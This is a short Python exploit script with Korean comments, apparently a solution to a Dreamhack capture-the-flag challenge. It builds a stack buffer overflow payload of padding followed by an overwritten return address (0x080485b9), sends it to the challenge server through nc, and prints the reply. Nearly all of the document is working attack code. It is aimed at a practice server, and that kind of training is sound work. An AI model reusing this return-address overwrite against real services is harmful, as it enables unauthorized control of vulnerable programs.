import sys
import subprocess
import struct

HOST = "host8.dreamhack.games"
PORT = 11390

payload = b'A' * 128 + b'B' * 4
ret_addr = struct.pack('<I', 0x080485b9)
payload += ret_addr

# nc 명령어를 subprocess로 실행
p = subprocess.Popen(['nc', HOST, str(PORT)], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)

# communicate() 함수로 페이로드를 전달하고 결과를 한번에 받음
# 이 함수가 알아서 stdin을 닫고, 프로세스가 끝날 때까지 기다려 줌
stdout, stderr = p.communicate(input=payload)

# 서버로부터 받은 응답을 출력
print(stdout.decode())

# 에러가 있었다면 에러도 출력
if stderr:
    print("Error:", stderr.decode())
